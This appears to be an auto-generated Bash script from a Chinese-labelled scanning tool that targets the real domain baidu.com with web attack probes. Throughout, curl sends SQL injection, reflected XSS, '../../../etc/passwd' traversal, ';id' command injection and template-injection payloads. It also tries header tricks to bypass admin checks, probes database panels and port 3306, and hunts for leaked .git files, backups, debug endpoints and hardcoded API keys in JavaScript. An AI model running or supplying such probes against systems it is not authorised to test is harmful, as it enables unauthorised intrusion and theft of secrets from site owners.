#!/bin/bash
# ================================================================================
# 灴螃蟹 - 快速漏洞验证脚本
# 目标: baidu.com
# 生成时间: 2026-07-24T20:08:50.694663
# ================================================================================

TARGET="baidu.com"
BASE_URL="http://$TARGET"

echo "================================================================================"
echo "  灴螃蟹快速漏洞验证脚本"
echo "  目标: $TARGET"
echo "================================================================================"

# -- 模块1: 错误响应探测 --
echo ""
echo "【模块1】错误响应反向探测"
echo "--------------------------------------------------------------------------------"
echo "[+] SQL注入错误触发..."
curl -s "$BASE_URL/?test=%27" | grep -iE "sql|mysql|postgresql|oracle|syntax|unclosed" && echo "  [!!!] 发现SQL注入错误特征" || echo "  [-] 未触发SQL错误"

echo ""
echo "[+] XSS反射测试..."
curl -s "$BASE_URL/?test=%3Cscript%3Ealert(1)%3C%2Fscript%3E" | grep -i "<script>" && echo "  [!!!] 发现XSS反射" || echo "  [-] 未反射XSS payload"

echo ""
echo "[+] 路径遍历测试..."
curl -s "$BASE_URL/?test=../../../etc/passwd" | grep -iE "root:|bin:|daemon:|nologin" && echo "  [!!!] 发现路径遍历" || echo "  [-] 未读取系统文件"

echo ""
echo "[+] 命令注入测试..."
curl -s "$BASE_URL/?test=;id" | grep -iE "uid=|gid=|groups=" && echo "  [!!!] 发现命令注入" || echo "  [-] 未执行系统命令"

echo ""
echo "[+] 模板注入测试..."
curl -s "$BASE_URL/?test=%7B%7B7*7%7D%7D" | grep "49" && echo "  [!!!] 发现模板注入" || echo "  [-] 未触发模板执行"

# -- 模块2: 权限探测 --
echo ""
echo "【模块2】权限探测"
echo "--------------------------------------------------------------------------------"
echo "[+] Header绕过测试 /admin ..."
curl -s -o /dev/null -w "X-Original-URL: %{http_code}
" -H "X-Original-URL: /admin" "$BASE_URL/"
curl -s -o /dev/null -w "X-Forwarded-For: %{http_code}
" -H "X-Forwarded-For: 127.0.0.1" "$BASE_URL/admin"
curl -s -o /dev/null -w "X-Real-IP: %{http_code}
" -H "X-Real-IP: 127.0.0.1" "$BASE_URL/admin"

# -- 模块3: 后台探测 --
echo ""
echo "【模块3】后台探测"
echo "--------------------------------------------------------------------------------"
    echo "  [+] 测试: /admin"; curl -s -o /dev/null -w "%{http_code}" "$BASE_URL/admin" | xargs -I{} echo "    状态: {}"

# -- 模块4: 数据库探测 --
echo ""
echo "【模块4】数据库探测"
echo "--------------------------------------------------------------------------------"
echo "[+] 数据库端口扫描..."
    echo "  [+] 端口: 3306 (MySQL)"; nc -z -w2 "$TARGET" 3306 2>/dev/null && echo "    开放" || echo "    关闭"

echo ""
echo "[+] 数据库管理界面探测..."
curl -s -o /dev/null -w "phpMyAdmin: %{http_code}
" "$BASE_URL/phpmyadmin"
curl -s -o /dev/null -w "pgAdmin: %{http_code}
" "$BASE_URL/pgadmin"
curl -s -o /dev/null -w "Mongo Express: %{http_code}
" "$BASE_URL/mongo"
curl -s -o /dev/null -w "Redis Admin: %{http_code}
" "$BASE_URL/redis"

# -- 模块5: 逆向探测 --
echo ""
echo "【模块5】逆向探测"
echo "--------------------------------------------------------------------------------"
echo "[+] 源码泄露探测..."
    echo "  [+] 测试: .git/config"; curl -s -o /dev/null -w "%{http_code}" "$BASE_URL/.git/config" | xargs -I{} echo "    状态: {}"

echo ""
echo "[+] SourceMap探测..."
curl -s -o /dev/null -w "main.js.map: %{http_code}
" "$BASE_URL/main.js.map"
curl -s -o /dev/null -w "app.js.map: %{http_code}
" "$BASE_URL/app.js.map"
curl -s -o /dev/null -w "bundle.js.map: %{http_code}
" "$BASE_URL/bundle.js.map"

echo ""
echo "[+] 调试接口探测..."
curl -s -o /dev/null -w "phpinfo.php: %{http_code}
" "$BASE_URL/phpinfo.php"
curl -s -o /dev/null -w "actuator: %{http_code}
" "$BASE_URL/actuator"
curl -s -o /dev/null -w "trace.axd: %{http_code}
" "$BASE_URL/trace.axd"

echo ""
echo "[+] 备份文件探测..."
curl -s -o /dev/null -w "index.php.bak: %{http_code}
" "$BASE_URL/index.php.bak"
curl -s -o /dev/null -w "config.php~: %{http_code}
" "$BASE_URL/config.php~"
curl -s -o /dev/null -w ".env.save: %{http_code}
" "$BASE_URL/.env.save"

echo ""
echo "[+] JS硬编码密钥探测..."
JS_URLS=$(curl -s "$BASE_URL" | grep -oE 'src="[^"]+\.js[^"]*"' | sed 's/src="//g' | sed 's/"//g' | head -5)
for js in $JS_URLS; do
    if [[ $js == http* ]]; then
        JS_URL="$js"
    elif [[ $js == /* ]]; then
        JS_URL="$BASE_URL$js"
    else
        JS_URL="$BASE_URL/$js"
    fi
    echo "  检查: $JS_URL"
    curl -s "$JS_URL" | grep -iE "api[_-]?key|secret[_-]?key|AKIA|AIza|sk_live_" && echo "    [!!!] 发现硬编码密钥" || echo "    [-] 未发现"
done

echo ""
echo "================================================================================"
echo "[+] 快速验证完成"
echo "================================================================================"
